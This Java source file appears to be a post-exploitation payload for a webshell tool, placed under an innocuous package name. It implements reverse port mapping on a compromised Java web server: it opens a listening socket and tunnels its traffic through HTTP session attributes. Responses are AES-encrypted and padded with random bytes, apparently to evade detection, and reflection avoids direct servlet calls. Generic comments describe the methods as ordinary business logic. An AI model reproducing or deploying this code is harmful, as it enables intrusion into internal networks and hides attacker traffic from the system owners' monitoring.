package com.feishu.client.payload.java;

import com.unboundid.util.StaticUtils;
import java.io.ByteArrayOutputStream;
import java.lang.reflect.Method;
import java.net.InetSocketAddress;
import java.net.SocketAddress;
import java.nio.ByteBuffer;
import java.nio.channels.ServerSocketChannel;
import java.nio.channels.SocketChannel;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Random;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import com.feishu.client.core.AppConstants;

public class ReversePortMap implements Runnable {
    public static String action;
    public static String listenPort;
    public static String socketHash;
    public static String extraData;
    private Object Request;
    private Object Response;
    private Object Session;
    private String threadType;
    private Map<String, Object> paramMap;

    /**
     * 作为入口方法接收上下文并触发结果写出。
     *
     * @param obj obj 参数
     * @return 处理后的结果数据
     */
    public boolean equals(Object obj) {
        Map<String, String> result = new HashMap<>();
        try {
            try {
                fillContext(obj);
                Map<String, Object> paramMap = new HashMap<>();
                paramMap.put("request", this.Request);
                paramMap.put("response", this.Response);
                paramMap.put("session", this.Session);
                if (action.equals(AppConstants.ACTION_CREATE)) {
                    String serverSocketHash = "reverseportmap_server_" + listenPort;
                    paramMap.put("serverSocketHash", serverSocketHash);
                    paramMap.put("listenPort", listenPort);
                    ServerSocketChannel serverSocketChannel = ServerSocketChannel.open();
                    serverSocketChannel.bind((SocketAddress) new InetSocketAddress(Integer.parseInt(listenPort)));
                    sessionSetAttribute(this.Session, serverSocketHash, serverSocketChannel);
                    serverSocketChannel.socket().setReuseAddress(true);
                    new Thread(new ReversePortMap("daemon", paramMap)).start();
                    result.put("status", "success");
                    result.put("msg", "success");
                } else if (action.equals(AppConstants.ACTION_LIST)) {
                    List<Map<String, String>> socketList = new ArrayList<>();
                    Enumeration keys = sessionGetAttributeNames(this.Session);
                    while (keys.hasMoreElements()) {
                        String socketHash2 = keys.nextElement().toString();
                        if (socketHash2.indexOf("reverseportmap") >= 0) {
                            Map<String, String> socketObj = new HashMap<>();
                            socketObj.put("socketHash", socketHash2);
                            socketList.add(socketObj);
                        }
                    }
                    result.put("status", "success");
                    result.put("msg", buildJsonArray(socketList, false));
                } else if (action.equals("read")) {
                    SocketChannel serverInnersocket = (SocketChannel) sessionGetAttribute(this.Session, socketHash);
                    serverInnersocket.configureBlocking(false);
                    ByteArrayOutputStream bos = new ByteArrayOutputStream();
                    ByteBuffer buf = ByteBuffer.allocate(512);
                    int length = serverInnersocket.read(buf);
                    while (length > 0) {
                        byte[] data = Arrays.copyOfRange(buf.array(), 0, length);
                        buf.clear();
                        bos.write(data);
                        length = serverInnersocket.read(buf);
                    }
                    if (length == -1) {
                        serverInnersocket.close();
                    }
                    result.put("status", "success");
                    result.put("msg", base64encode(bos.toByteArray()));
                } else if (action.equals("write")) {
                    SocketChannel serverInnersocket2 = (SocketChannel) sessionGetAttribute(this.Session, socketHash);
                    byte[] extraDataByte = base64decode(extraData);
                    ByteBuffer buf2 = ByteBuffer.allocate(extraDataByte.length);
                    buf2.clear();
                    buf2.put(extraDataByte);
                    buf2.flip();
                    while (buf2.hasRemaining()) {
                        serverInnersocket2.write(buf2);
                    }
                    result.put("status", "success");
                    result.put("msg", "ok");
                } else if (action.equals("stop")) {
                    Enumeration keys2 = sessionGetAttributeNames(this.Session);
                    while (keys2.hasMoreElements()) {
                        String socketHash3 = keys2.nextElement().toString();
                        if (socketHash3.startsWith("reverseportmap_socket_" + listenPort)) {
                            try {
                                SocketChannel serverInnersocket3 = (SocketChannel) sessionGetAttribute(this.Session, socketHash3);
                                sessionRemoveAttribute(this.Session, socketHash3);
                                serverInnersocket3.close();
                            } catch (Exception e) {
                                e.printStackTrace();
                            }
                        }
                    }
                    try {
                        String serverSocketHash2 = "reverseportmap_server_" + listenPort;
                        ServerSocketChannel serverSocket = (ServerSocketChannel) sessionGetAttribute(this.Session, serverSocketHash2);
                        sessionRemoveAttribute(this.Session, serverSocketHash2);
                        serverSocket.close();
                    } catch (Exception e2) {
                    }
                    result.put("status", "success");
                    result.put("msg", "服务侧Socket资源已释放。");
                } else if (action.equals("close")) {
                    try {
                        SocketChannel serverInnersocket4 = (SocketChannel) sessionGetAttribute(this.Session, socketHash);
                        serverInnersocket4.close();
                        sessionRemoveAttribute(this.Session, socketHash);
                    } catch (Exception e3) {
                        e3.printStackTrace();
                    }
                    result.put("status", "success");
                    result.put("msg", "服务侧Socket资源已释放。");
                }
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    write.invoke(so, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                    return true;
                } catch (Exception e4) {
                    e4.printStackTrace();
                    return true;
                }
            } catch (Exception e5) {
                result.put("status", "fail");
                result.put("msg", action + ":" + e5.getMessage());
                try {
                    Object so2 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write2 = so2.getClass().getMethod("write", byte[].class);
                    write2.invoke(so2, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so2.getClass().getMethod("flush", new Class[0]).invoke(so2, new Object[0]);
                    so2.getClass().getMethod("close", new Class[0]).invoke(so2, new Object[0]);
                    return true;
                } catch (Exception e6) {
                    e6.printStackTrace();
                    return true;
                }
            }
        } catch (Throwable th) {
            try {
                Object so3 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write3 = so3.getClass().getMethod("write", byte[].class);
                write3.invoke(so3, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                so3.getClass().getMethod("flush", new Class[0]).invoke(so3, new Object[0]);
                so3.getClass().getMethod("close", new Class[0]).invoke(so3, new Object[0]);
            } catch (Exception e7) {
                e7.printStackTrace();
            }
            throw th;
        }
    }

    public ReversePortMap(String threadType, Map<String, Object> paramMap) {
        this.threadType = threadType;
        this.paramMap = paramMap;
    }

    public ReversePortMap() {
    }

    /**
     * 运行 run 相关数据或状态。
     *
     */
    @Override // java.lang.Runnable
    public void run() {
        if (this.threadType.equals("daemon")) {
            try {
                Object session = this.paramMap.get("session");
                String serverSocketHash = this.paramMap.get("serverSocketHash").toString();
                ServerSocketChannel serverSocketChannel = (ServerSocketChannel) sessionGetAttribute(session, serverSocketHash);
                String listenPort2 = this.paramMap.get("listenPort").toString();
                while (true) {
                    try {
                        SocketChannel serverInnersocket = serverSocketChannel.accept();
                        Map<String, Object> paramMap = new HashMap<>();
                        paramMap.put("session", session);
                        String serverInnersocketHash = "reverseportmap_socket_" + listenPort2 + "_" + serverInnersocket.socket().getInetAddress().getHostAddress() + "_" + serverInnersocket.socket().getPort();
                        paramMap.put("serverInnersocketHash", serverInnersocketHash);
                        sessionSetAttribute(session, serverInnersocketHash, serverInnersocket);
                    } catch (Exception e) {
                        return;
                    }
                }
            } catch (Exception e2) {
                e2.printStackTrace();
            }
        }
    }

    /**
     * 填充 fillContext 相关数据或状态。
     *
     * @param obj obj 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map<String, Object> objMap = (Map) obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    /**
     * 构建 buildJson 相关数据或状态。
     *
     * @param entity entity 参数
     * @param encode encode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                if (version.compareTo("1.9") >= 0) {
                    getClass();
                    Class<?> cls = Class.forName("java.util.Base64");
                    Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
                    value = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, value.getBytes("UTF-8"));
                } else {
                    getClass();
                    Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
                    value = ((String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, value.getBytes("UTF-8"))).replace(StaticUtils.EOL_LF, "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    /**
     * 处理 base64decode 业务逻辑。
     *
     * @param base64Text base64Text 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] base64decode(String base64Text) throws Exception {
        byte[] result;
        String version = System.getProperty("java.version");
        if (version.compareTo("1.9") >= 0) {
            getClass();
            Class<?> cls = Class.forName("java.util.Base64");
            Object Decoder = cls.getMethod("getDecoder", null).invoke(cls, null);
            result = (byte[]) Decoder.getClass().getMethod("decode", String.class).invoke(Decoder, base64Text);
        } else {
            getClass();
            Object Decoder2 = Class.forName("sun.misc.BASE64Decoder").newInstance();
            result = (byte[]) Decoder2.getClass().getMethod("decodeBuffer", String.class).invoke(Decoder2, base64Text);
        }
        return result;
    }

    /**
     * 处理 base64encode 业务逻辑。
     *
     * @param content content 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private static String base64encode(byte[] content) throws Exception {
        String result;
        String version = System.getProperty("java.version");
        if (version.compareTo("1.9") >= 0) {
            Class<?> cls = Class.forName("java.util.Base64");
            Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
            result = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, content);
        } else {
            Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
            String result2 = (String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, content);
            result = result2.replace(StaticUtils.EOL_LF, "").replace("\r", "");
        }
        return result;
    }

    /**
     * 构建 buildJsonArray 相关数据或状态。
     *
     * @param list list 参数
     * @param encode encode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String buildJsonArray(List<Map<String, String>> list, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        sb.append(AppConstants.LEFT_BRACKET);
        for (Map<String, String> entity : list) {
            sb.append(buildJson(entity, encode) + ",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("]");
        return sb.toString();
    }

    /**
     * 加密 Encrypt 相关数据或状态。
     *
     * @param bs bs 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, AppConstants.AES_ALGORITHM);
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        bos.write(getMagic());
        return bos.toByteArray();
    }

    /**
     * 处理 sessionGetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @return 处理后的结果数据
     */
    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 sessionSetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @param value value 参数
     */
    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception e) {
        }
    }

    /**
     * 处理 sessionGetAttributeNames 业务逻辑。
     *
     * @param session session 参数
     * @return 处理后的结果数据
     */
    private Enumeration sessionGetAttributeNames(Object session) {
        Enumeration result = null;
        try {
            result = (Enumeration) session.getClass().getMethod("getAttributeNames", new Class[0]).invoke(session, new Object[0]);
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 sessionRemoveAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     */
    private void sessionRemoveAttribute(Object session, String key) {
        try {
            session.getClass().getMethod("removeAttribute", new Class[0]).invoke(session, key);
        } catch (Exception e) {
        }
    }

    /**
     * 获取 getMagic 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; i++) {
            buf[i] = (byte) random.nextInt(256);
        }
        return buf;
    }
}
